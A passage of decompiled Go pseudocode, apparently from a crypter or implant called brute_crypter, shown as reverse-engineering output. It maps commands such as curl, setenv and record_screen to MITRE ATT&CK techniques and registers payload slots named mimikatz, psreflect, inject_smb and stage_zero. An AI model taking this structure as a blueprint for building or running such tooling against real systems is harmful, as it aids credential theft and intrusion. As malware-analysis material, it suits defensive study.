  if ( dword_B89DB0 != 0 )
  {
    v609 = runtime.gcWriteBarrier2();
    v608 = (`interface {}` *)v855;
    *v609 = v855;
    v609[1] = *v607;
  }
  else
  {
    v608 = (`interface {}` *)v855;
  }
  *v607 = v608;
  memset(&v743.Technique, 0, sizeof(v743.Technique));
  v743.Tactic = sDefenseEvasion;
  v972 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v972)[0].len = 66;
  (*v972)[0].str = (uint8 *)"Use Alternate Authentication Material: Pass the Hash (T1550 - 002)";
  v743.Technique.array = (string *)v972;
  v743.Technique.len = 1;
  v743.Technique.cap = 1;
  v808 = v743;
  memset(&v742.Technique, 0, sizeof(v742.Technique));
  v742.Tactic = sPrivilegeEscal;
  v973 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v973)[0].len = 33;
  (*v973)[0].str = (uint8 *)"Valid Accounts (T1078 - 002, 003)";
  (*v973)[1].len = 44;
  (*v973)[1].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 003)";
  v742.Technique.array = (string *)v973;
  v742.Technique.len = 2;
  v742.Technique.cap = 2;
  v848 = v742;
  memset(&v787.Technique, 0, sizeof(v787.Technique));
  v787.Tactic = sExecutionTa000;
  v974 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v974)[0].len = 52;
  (*v974)[0].str = (uint8 *)"Command and Scripting Interpreter (T1059 - 001, 003)";
  v787.Technique.array = (string *)v974;
  v787.Technique.len = 1;
  v787.Technique.cap = 1;
  `p_[3]interface {}` = (`[3]interface {}` *)runtime.newobject(&`RTYPE_[3]interface {}`);
  v610 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*`p_[3]interface {}`)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v611 = runtime.gcWriteBarrier2();
    *v611 = v610;
    v611[1] = (*`p_[3]interface {}`)[0].data;
  }
  (*`p_[3]interface {}`)[0].data = v610;
  v612 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v848);
  (*`p_[3]interface {}`)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v613 = runtime.gcWriteBarrier2();
    *v613 = v612;
    v613[1] = (*`p_[3]interface {}`)[1].data;
  }
  (*`p_[3]interface {}`)[1].data = v612;
  v614 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v787);
  (*`p_[3]interface {}`)[2].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v615 = runtime.gcWriteBarrier2();
    *v615 = v614;
    v615[1] = (*`p_[3]interface {}`)[2].data;
  }
  (*`p_[3]interface {}`)[2].data = v614;
  v616 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C1B0, 3);
  v616[1] = (`interface {}` *)&unk_3;
  v616[2] = (`interface {}` *)&unk_3;
  if ( dword_B89DB0 != 0 )
  {
    v618 = runtime.gcWriteBarrier2();
    v617 = (`interface {}` *)`p_[3]interface {}`;
    *v618 = `p_[3]interface {}`;
    v618[1] = *v616;
  }
  else
  {
    v617 = (`interface {}` *)`p_[3]interface {}`;
  }
  *v616 = v617;
  memset(&v741.Technique, 0, sizeof(v741.Technique));
  v741.Tactic = sCommandAndCont;
  v975 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v975)[0].len = 29;
  (*v975)[0].str = (uint8 *)"Ingress Tool Transfer (T1105)";
  v741.Technique.array = (string *)v975;
  v741.Technique.len = 1;
  v741.Technique.cap = 1;
  v787 = v741;
  v853 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v619 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v787);
  (*v853)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v620 = runtime.gcWriteBarrier2();
    *v620 = v619;
    v620[1] = (*v853)[0].data;
  }
  (*v853)[0].data = v619;
  v621 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "curl", 4);
  v621[1] = (`interface {}` *)&unk_1;
  v621[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v623 = runtime.gcWriteBarrier2();
    v622 = (`interface {}` *)v853;
    *v623 = v853;
    v623[1] = *v621;
  }
  else
  {
    v622 = (`interface {}` *)v853;
  }
  *v621 = v622;
  memset(&v740.Technique, 0, sizeof(v740.Technique));
  v740.Tactic = sDefenseEvasion;
  v976 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v976)[0].len = 35;
  (*v976)[0].str = (uint8 *)"Hijack Execution Flow (T1574 - 007)";
  v740.Technique.array = (string *)v976;
  v740.Technique.len = 1;
  v740.Technique.cap = 1;
  v787 = v740;
  memset(&v739.Technique, 0, sizeof(v739.Technique));
  v739.Tactic = sPrivilegeEscal;
  v977 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v977)[0].len = 35;
  (*v977)[0].str = (uint8 *)"Hijack Execution Flow (T1574 - 007)";
  v739.Technique.array = (string *)v977;
  v739.Technique.len = 1;
  v739.Technique.cap = 1;
  v848 = v739;
  v852 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v624 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v787);
  (*v852)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v625 = runtime.gcWriteBarrier2();
    *v625 = v624;
    v625[1] = (*v852)[0].data;
  }
  (*v852)[0].data = v624;
  v626 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v848);
  (*v852)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v627 = runtime.gcWriteBarrier2();
    *v627 = v626;
    v627[1] = (*v852)[1].data;
  }
  (*v852)[1].data = v626;
  v628 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "setenv", 6);
  v628[1] = (`interface {}` *)&unk_2;
  v628[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v630 = runtime.gcWriteBarrier2();
    v629 = (`interface {}` *)v852;
    *v630 = v852;
    v630[1] = *v628;
  }
  else
  {
    v629 = (`interface {}` *)v852;
  }
  *v628 = v629;
  memset(&v737.Technique, 0, sizeof(v737.Technique));
  v737.Tactic = sDiscoveryTa000;
  v978 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v978)[0].len = 36;
  (*v978)[0].str = (uint8 *)"File and Directory Discovery (T1083)";
  v737.Technique.array = (string *)v978;
  v737.Technique.len = 1;
  v737.Technique.cap = 1;
  v848 = v737;
  v851 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v631 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v848);
  (*v851)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v632 = runtime.gcWriteBarrier2();
    *v632 = v631;
    v632[1] = (*v851)[0].data;
  }
  (*v851)[0].data = v631;
  v633 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C1B3, 3);
  v633[1] = (`interface {}` *)&unk_1;
  v633[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v635 = runtime.gcWriteBarrier2();
    v634 = (`interface {}` *)v851;
    *v635 = v851;
    v635[1] = *v633;
  }
  else
  {
    v634 = (`interface {}` *)v851;
  }
  *v633 = v634;
  memset(&v736.Technique, 0, sizeof(v736.Technique));
  v736.Tactic = sCollectionTa00;
  v979 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v979)[0].len = 22;
  (*v979)[0].str = (uint8 *)"Screen Capture (T1113)";
  v736.Technique.array = (string *)v979;
  v736.Technique.len = 1;
  v736.Technique.cap = 1;
  v848 = v736;
  v850 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v636 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v848);
  (*v850)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v637 = runtime.gcWriteBarrier2();
    *v637 = v636;
    v637[1] = (*v850)[0].data;
  }
  (*v850)[0].data = v636;
  result = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "record_screen", 13);
  result[1] = (`interface {}` *)&unk_1;
  result[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v641 = runtime.gcWriteBarrier4();
    v639 = (`interface {}` *)v850;
    *v641 = v850;
    v641[1] = *result;
    v640 = v730;
    v641[2] = (void *)v730;
    v641[3] = (void *)qword_B59008;
  }
  else
  {
    v639 = (`interface {}` *)v850;
    v640 = v730;
  }
  *result = v639;
  qword_B59008 = v640;
  return result;
}


/* ---- main.map.init.1  @ ./brute_crypter.go:13  ---- */
// main.map.init.1
void **__golang main.map.init.1(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rax
  void *v3; // rdx
  __int64 v4; // rax
  void *v5; // rdx
  void **v6; // rax
  __int64 v7; // rcx
  void **v8; // r11
  __int64 v9; // rax
  void *v10; // rdx
  __int64 v11; // rax
  void *v12; // rdx
  void **v13; // rax
  __int64 v14; // rcx
  void **v15; // r11
  __int64 v16; // rax
  void *v17; // rdx
  __int64 v18; // rax
  void *v19; // rdx
  void **v20; // rax
  __int64 v21; // rcx
  void **v22; // r11
  __int64 v23; // rax
  void *v24; // rdx
  __int64 v25; // rax
  void *v26; // rdx
  void **v27; // rax
  __int64 v28; // rcx
  void **v29; // r11
  __int64 v30; // rax
  void *v31; // rdx
  __int64 v32; // rax
  void *v33; // rdx
  void **v34; // rax
  __int64 v35; // rcx
  void **v36; // r11
  __int64 v37; // rax
  void *v38; // rdx
  __int64 v39; // rax
  void *v40; // rdx
  void **v41; // rax
  __int64 v42; // rcx
  void **v43; // r11
  __int64 v44; // rax
  void *v45; // rdx
  __int64 v46; // rax
  void *v47; // rdx
  void **v48; // rax
  __int64 v49; // rcx
  void **v50; // r11
  __int64 v51; // rax
  void *v52; // rdx
  __int64 v53; // rax
  void *v54; // rdx
  void **v55; // rax
  __int64 v56; // rcx
  void **v57; // r11
  __int64 v58; // rax
  void *v59; // rdx
  __int64 v60; // rax
  void *v61; // rdx
  void **v62; // rax
  __int64 v63; // rcx
  void **v64; // r11
  __int64 v65; // rax
  void *v66; // rdx
  __int64 v67; // rax
  void *v68; // rdx
  void **v69; // rax
  __int64 v70; // rcx
  void **v71; // r11
  __int64 v72; // rax
  void *v73; // rdx
  __int64 v74; // rax
  void *v75; // rdx
  void **result; // rax
  __int64 v77; // rcx
  __int64 v78; // rdx
  void **v79; // r11
  __int64 v80; // [rsp+0h] [rbp-68h]
  __int64 v81; // [rsp+8h] [rbp-60h]
  __int64 v82; // [rsp+10h] [rbp-58h]
  __int64 v83; // [rsp+18h] [rbp-50h]
  __int64 v84; // [rsp+20h] [rbp-48h]
  __int64 v85; // [rsp+28h] [rbp-40h]
  __int64 v86; // [rsp+30h] [rbp-38h]
  __int64 v87; // [rsp+38h] [rbp-30h]
  __int64 v88; // [rsp+40h] [rbp-28h]
  __int64 v89; // [rsp+48h] [rbp-20h]
  __int64 v90; // [rsp+50h] [rbp-18h]
  __int64 v91; // [rsp+58h] [rbp-10h]
  char v92; // [rsp+60h] [rbp-8h] BYREF

  while ( (unsigned __int64)&v92 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v91 = runtime.makemap(&`RTYPE_map[string]map[string][]uint8`, 11, 0);
  v90 = runtime.makemap_small(v91);
  v2 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v90, &unk_84C11D, 3);
  *(_OWORD *)(v2 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v3 = *(void **)v2;
    *runtime.gcWriteBarrier1() = v3;
  }
  *(_QWORD *)v2 = &unk_B89820;
  v4 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v90, &unk_84C120, 3);
  *(_OWORD *)(v4 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v5 = *(void **)v4;
    *runtime.gcWriteBarrier1() = v5;
  }
  *(_QWORD *)v4 = &unk_B89820;
  v6 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_http", 11);
  if ( dword_B89DB0 != 0 )
  {
    v8 = runtime.gcWriteBarrier2();
    v7 = v90;
    *v8 = (void *)v90;
    v8[1] = *v6;
  }
  else
  {
    v7 = v90;
  }
  *v6 = (void *)v7;
  v89 = runtime.makemap_small(v6);
  v9 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v89, &unk_84C11D, 3);
  *(_OWORD *)(v9 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v10 = *(void **)v9;
    *runtime.gcWriteBarrier1() = v10;
  }
  *(_QWORD *)v9 = &unk_B89820;
  v11 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v89, &unk_84C120, 3);
  *(_OWORD *)(v11 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v12 = *(void **)v11;
    *runtime.gcWriteBarrier1() = v12;
  }
  *(_QWORD *)v11 = &unk_B89820;
  v13 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_http_min", 15);
  if ( dword_B89DB0 != 0 )
  {
    v15 = runtime.gcWriteBarrier2();
    v14 = v89;
    *v15 = (void *)v89;
    v15[1] = *v13;
  }
  else
  {
    v14 = v89;
  }
  *v13 = (void *)v14;
  v88 = runtime.makemap_small(v13);
  v16 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v88, &unk_84C11D, 3);
  *(_OWORD *)(v16 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v17 = *(void **)v16;
    *runtime.gcWriteBarrier1() = v17;
  }
  *(_QWORD *)v16 = &unk_B89820;
  v18 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v88, &unk_84C120, 3);
  *(_OWORD *)(v18 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v19 = *(void **)v18;
    *runtime.gcWriteBarrier1() = v19;
  }
  *(_QWORD *)v18 = &unk_B89820;
  v20 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_http_net", 15);
  if ( dword_B89DB0 != 0 )
  {
    v22 = runtime.gcWriteBarrier2();
    v21 = v88;
    *v22 = (void *)v88;
    v22[1] = *v20;
  }
  else
  {
    v21 = v88;
  }
  *v20 = (void *)v21;
  v87 = runtime.makemap_small(v20);
  v23 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v87, &unk_84C11D, 3);
  *(_OWORD *)(v23 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v24 = *(void **)v23;
    *runtime.gcWriteBarrier1() = v24;
  }
  *(_QWORD *)v23 = &unk_B89820;
  v25 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v87, &unk_84C120, 3);
  *(_OWORD *)(v25 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v26 = *(void **)v25;
    *runtime.gcWriteBarrier1() = v26;
  }
  *(_QWORD *)v25 = &unk_B89820;
  v27 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_tcp", 10);
  if ( dword_B89DB0 != 0 )
  {
    v29 = runtime.gcWriteBarrier2();
    v28 = v87;
    *v29 = (void *)v87;
    v29[1] = *v27;
  }
  else
  {
    v28 = v87;
  }
  *v27 = (void *)v28;
  v86 = runtime.makemap_small(v27);
  v30 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v86, &unk_84C11D, 3);
  *(_OWORD *)(v30 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v31 = *(void **)v30;
    *runtime.gcWriteBarrier1() = v31;
  }
  *(_QWORD *)v30 = &unk_B89820;
  v32 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v86, &unk_84C120, 3);
  *(_OWORD *)(v32 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v33 = *(void **)v32;
    *runtime.gcWriteBarrier1() = v33;
  }
  *(_QWORD *)v32 = &unk_B89820;
  v34 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_tcp_min", 14);
  if ( dword_B89DB0 != 0 )
  {
    v36 = runtime.gcWriteBarrier2();
    v35 = v86;
    *v36 = (void *)v86;
    v36[1] = *v34;
  }
  else
  {
    v35 = v86;
  }
  *v34 = (void *)v35;
  v85 = runtime.makemap_small(v34);
  v37 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v85, &unk_84C11D, 3);
  *(_OWORD *)(v37 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v38 = *(void **)v37;
    *runtime.gcWriteBarrier1() = v38;
  }
  *(_QWORD *)v37 = &unk_B89820;
  v39 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v85, &unk_84C120, 3);
  *(_OWORD *)(v39 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v40 = *(void **)v39;
    *runtime.gcWriteBarrier1() = v40;
  }
  *(_QWORD *)v39 = &unk_B89820;
  v41 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_tcp_net", 14);
  if ( dword_B89DB0 != 0 )
  {
    v43 = runtime.gcWriteBarrier2();
    v42 = v85;
    *v43 = (void *)v85;
    v43[1] = *v41;
  }
  else
  {
    v42 = v85;
  }
  *v41 = (void *)v42;
  v84 = runtime.makemap_small(v41);
  v44 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v84, &unk_84C11D, 3);
  *(_OWORD *)(v44 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v45 = *(void **)v44;
    *runtime.gcWriteBarrier1() = v45;
  }
  *(_QWORD *)v44 = &unk_B89820;
  v46 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v84, &unk_84C120, 3);
  *(_OWORD *)(v46 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v47 = *(void **)v46;
    *runtime.gcWriteBarrier1() = v47;
  }
  *(_QWORD *)v46 = &unk_B89820;
  v48 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_smb", 10);
  if ( dword_B89DB0 != 0 )
  {
    v50 = runtime.gcWriteBarrier2();
    v49 = v84;
    *v50 = (void *)v84;
    v50[1] = *v48;
  }
  else
  {
    v49 = v84;
  }
  *v48 = (void *)v49;
  v83 = runtime.makemap_small(v48);
  v51 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v83, &unk_84C11D, 3);
  *(_OWORD *)(v51 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v52 = *(void **)v51;
    *runtime.gcWriteBarrier1() = v52;
  }
  *(_QWORD *)v51 = &unk_B89820;
  v53 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v83, &unk_84C120, 3);
  *(_OWORD *)(v53 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v54 = *(void **)v53;
    *runtime.gcWriteBarrier1() = v54;
  }
  *(_QWORD *)v53 = &unk_B89820;
  v55 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_smb_min", 14);
  if ( dword_B89DB0 != 0 )
  {
    v57 = runtime.gcWriteBarrier2();
    v56 = v83;
    *v57 = (void *)v83;
    v57[1] = *v55;
  }
  else
  {
    v56 = v83;
  }
  *v55 = (void *)v56;
  v82 = runtime.makemap_small(v55);
  v58 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v82, &unk_84C11D, 3);
  *(_OWORD *)(v58 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v59 = *(void **)v58;
    *runtime.gcWriteBarrier1() = v59;
  }
  *(_QWORD *)v58 = &unk_B89820;
  v60 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v82, &unk_84C120, 3);
  *(_OWORD *)(v60 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v61 = *(void **)v60;
    *runtime.gcWriteBarrier1() = v61;
  }
  *(_QWORD *)v60 = &unk_B89820;
  v62 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "inject_smb_net", 14);
  if ( dword_B89DB0 != 0 )
  {
    v64 = runtime.gcWriteBarrier2();
    v63 = v82;
    *v64 = (void *)v82;
    v64[1] = *v62;
  }
  else
  {
    v63 = v82;
  }
  *v62 = (void *)v63;
  v81 = runtime.makemap_small(v62);
  v65 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v81, &unk_84C11D, 3);
  *(_OWORD *)(v65 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v66 = *(void **)v65;
    *runtime.gcWriteBarrier1() = v66;
  }
  *(_QWORD *)v65 = &unk_B89820;
  v67 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v81, &unk_84C120, 3);
  *(_OWORD *)(v67 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v68 = *(void **)v67;
    *runtime.gcWriteBarrier1() = v68;
  }
  *(_QWORD *)v67 = &unk_B89820;
  v69 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "psreflect", 9);
  if ( dword_B89DB0 != 0 )
  {
    v71 = runtime.gcWriteBarrier2();
    v70 = v81;
    *v71 = (void *)v81;
    v71[1] = *v69;
  }
  else
  {
    v70 = v81;
  }
  *v69 = (void *)v70;
  v80 = runtime.makemap_small(v69);
  v72 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v80, &unk_84C11D, 3);
  *(_OWORD *)(v72 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v73 = *(void **)v72;
    *runtime.gcWriteBarrier1() = v73;
  }
  *(_QWORD *)v72 = &unk_B89820;
  v74 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v80, &unk_84C120, 3);
  *(_OWORD *)(v74 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v75 = *(void **)v74;
    *runtime.gcWriteBarrier1() = v75;
  }
  *(_QWORD *)v74 = &unk_B89820;
  result = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v91, "mimikatz", 8);
  if ( dword_B89DB0 != 0 )
  {
    v79 = runtime.gcWriteBarrier4();
    v77 = v80;
    *v79 = (void *)v80;
    v79[1] = *result;
    v78 = v91;
    v79[2] = (void *)v91;
    v79[3] = (void *)qword_B59148;
  }
  else
  {
    v77 = v80;
    v78 = v91;
  }
  *result = (void *)v77;
  qword_B59148 = v78;
  return result;
}


/* ---- main.map.init.2  @ ./brute_crypter.go:13  ---- */
// main.map.init.2
void **__golang main.map.init.2(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rax
  void *v3; // rdx
  __int64 v4; // rax
  void *v5; // rdx
  void **v6; // rax
  __int64 v7; // rcx
  void **v8; // r11
  __int64 v9; // rax
  void *v10; // rdx
  __int64 v11; // rax
  void *v12; // rdx
  void **result; // rax
  __int64 v14; // rcx
  __int64 v15; // rdx
  void **v16; // r11
  __int64 v17; // [rsp+0h] [rbp-20h]
  __int64 v18; // [rsp+8h] [rbp-18h]
  __int64 v19; // [rsp+10h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+20h] [rbp+0h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v19 = runtime.makemap_small(a1);
  v18 = runtime.makemap_small(v19);
  v2 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v18, &unk_84C11D, 3);
  *(_OWORD *)(v2 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v3 = *(void **)v2;
    *runtime.gcWriteBarrier1() = v3;
  }
  *(_QWORD *)v2 = &unk_B89820;
  v4 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v18, &unk_84C120, 3);
  *(_OWORD *)(v4 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v5 = *(void **)v4;
    *runtime.gcWriteBarrier1() = v5;
  }
  *(_QWORD *)v4 = &unk_B89820;
  v6 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v19, "dllbase_o", 9);
  if ( dword_B89DB0 != 0 )
  {
    v8 = runtime.gcWriteBarrier2();
    v7 = v18;
    *v8 = (void *)v18;
    v8[1] = *v6;
  }
  else
  {
    v7 = v18;
  }
  *v6 = (void *)v7;
  v17 = runtime.makemap_small(v6);
  v9 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v17, &unk_84C11D, 3);
  *(_OWORD *)(v9 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v10 = *(void **)v9;
    *runtime.gcWriteBarrier1() = v10;
  }
  *(_QWORD *)v9 = &unk_B89820;
  v11 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v17, &unk_84C120, 3);
  *(_OWORD *)(v11 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v12 = *(void **)v11;
    *runtime.gcWriteBarrier1() = v12;
  }
  *(_QWORD *)v11 = &unk_B89820;
  result = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v19, "svcbase_o", 9);
  if ( dword_B89DB0 != 0 )
  {
    v16 = runtime.gcWriteBarrier4();
    v14 = v17;
    *v16 = (void *)v17;
    v16[1] = *result;
    v15 = v19;
    v16[2] = (void *)v19;
    v16[3] = (void *)qword_B59150;
  }
  else
  {
    v14 = v17;
    v15 = v19;
  }
  *result = (void *)v14;
  qword_B59150 = v15;
  return result;
}


/* ---- main.map.init.3  @ ./brute_crypter.go:13  ---- */
// main.map.init.3
void **__golang main.map.init.3(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rax
  void *v3; // rdx
  __int64 v4; // rax
  void *v5; // rdx
  void **v6; // rax
  __int64 v7; // rcx
  void **v8; // r11
  __int64 v9; // rax
  void *v10; // rdx
  __int64 v11; // rax
  void *v12; // rdx
  void **v13; // rax
  __int64 v14; // rcx
  void **v15; // r11
  __int64 v16; // rax
  void *v17; // rdx
  __int64 v18; // rax
  void *v19; // rdx
  void **v20; // rax
  __int64 v21; // rcx
  void **v22; // r11
  __int64 v23; // rax
  void *v24; // rdx
  __int64 v25; // rax
  void *v26; // rdx
  void **v27; // rax
  __int64 v28; // rcx
  void **v29; // r11
  __int64 v30; // rax
  void *v31; // rdx
  __int64 v32; // rax
  void *v33; // rdx
  void **v34; // rax
  __int64 v35; // rcx
  void **v36; // r11
  __int64 v37; // rax
  void *v38; // rdx
  __int64 v39; // rax
  void *v40; // rdx
  void **result; // rax
  __int64 v42; // rcx
  __int64 v43; // rdx
  void **v44; // r11
  __int64 v45; // [rsp+0h] [rbp-40h]
  __int64 v46; // [rsp+8h] [rbp-38h]
  __int64 v47; // [rsp+10h] [rbp-30h]
  __int64 v48; // [rsp+18h] [rbp-28h]
  __int64 v49; // [rsp+20h] [rbp-20h]
  __int64 v50; // [rsp+28h] [rbp-18h]
  __int64 v51; // [rsp+30h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+40h] [rbp+0h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v51 = runtime.makemap_small(a1);
  v50 = runtime.makemap_small(v51);
  v2 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v50, &unk_84C11D, 3);
  *(_OWORD *)(v2 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v3 = *(void **)v2;
    *runtime.gcWriteBarrier1() = v3;
  }
  *(_QWORD *)v2 = &unk_B89820;
  v4 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v50, &unk_84C120, 3);
  *(_OWORD *)(v4 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v5 = *(void **)v4;
    *runtime.gcWriteBarrier1() = v5;
  }
  *(_QWORD *)v4 = &unk_B89820;
  v6 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v51, "stage_zero_rtl", 14);
  if ( dword_B89DB0 != 0 )
  {
    v8 = runtime.gcWriteBarrier2();
    v7 = v50;
    *v8 = (void *)v50;
    v8[1] = *v6;
  }
  else
  {
    v7 = v50;
  }
  *v6 = (void *)v7;
  v49 = runtime.makemap_small(v6);
  v9 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v49, &unk_84C11D, 3);
  *(_OWORD *)(v9 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v10 = *(void **)v9;
    *runtime.gcWriteBarrier1() = v10;
  }
  *(_QWORD *)v9 = &unk_B89820;
  v11 = runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v49, &unk_84C120, 3);
  *(_OWORD *)(v11 + 8) = 0;
  if ( dword_B89DB0 != 0 )
  {
    v12 = *(void **)v11;
    *runtime.gcWriteBarrier1() = v12;
  }
  *(_QWORD *)v11 = &unk_B89820;
  v13 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, v51, "stage_zero_wait", 15);
  if ( dword_B89DB0 != 0 )
  {
    v15 = runtime.gcWriteBarrier2();
    v14 = v49;
    *v15 = (void *)v49;
    v15[1] = *v13;
  }
  else
  {
    v14 = v49;
  }
  *v13 = (void *)v14;
  v48 = runtime.makemap_small(v13);
